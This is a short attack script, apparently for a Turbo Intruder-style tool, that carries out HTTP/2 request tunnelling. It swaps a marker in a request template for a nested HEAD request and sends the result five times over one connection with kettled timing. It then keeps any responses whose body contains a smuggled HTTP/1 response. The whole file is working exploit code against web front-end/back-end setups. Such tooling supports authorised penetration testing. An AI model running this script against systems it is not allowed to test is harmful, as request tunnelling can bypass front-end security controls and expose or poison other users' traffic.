// HTTP/2 request tunnelling (HTTP Request Smuggler H2-TUNNEL): target.req (no %s) has FOO BAR AAH where the tunnelled request goes, e.g. as the body after Content-Length: 0; it is replaced by a HEAD / request (or base_input) and sent kettled 5 times over one connection; keeps responses whose body contains an HTTP/1 response.
fn queue_requests(target, wordlists) {
    if !target.req.contains("FOO BAR AAH") { throw "smuggle-h2-tunnel: target.req needs the marker FOO BAR AAH"; }
    let engine = request_engine(#{ endpoint: target.endpoint, engine: "http2", concurrent_connections: 1, requests_per_connection: 5 });
    // The last line is no request: the back-end drops the connection instead of queueing a stray response.
    let nested = if target.base_input == "" { "HEAD / HTTP/1.1\r\nHost: " + target.endpoint.split("://")[1] + "\r\n\r\nX-NoResponseQueue-Poisoning" } else { target.base_input };
    if !nested.contains("\r") { nested.replace("\n", "\r\n"); }
    let attack = target.req;
    attack.replace("FOO BAR AAH", nested);
    // As upstream: Content-Length stays as written unless the marker follows the last chunk.
    // Searched in the body only: a header block ending in Content-Length: 0 would match too.
    let fix = target.req.sub_string(target.req.index_of("\r\n\r\n") + 4).contains("0\r\n\r\nFOO BAR AAH");
    for i in 0..5 {
        engine.queue(attack, (), #{ kettled: true, fix_content_length: fix });
        sleep(100);
    }
}
fn handle_response(req, interesting) {
    let response = req.response;
    let body_at = response.index_of("\r\n\r\n");
    if body_at >= 0 && regex_is_match("HTTP/1\\.[01] [0-9]", response.sub_string(body_at + 4)) { table.add(req); }
}
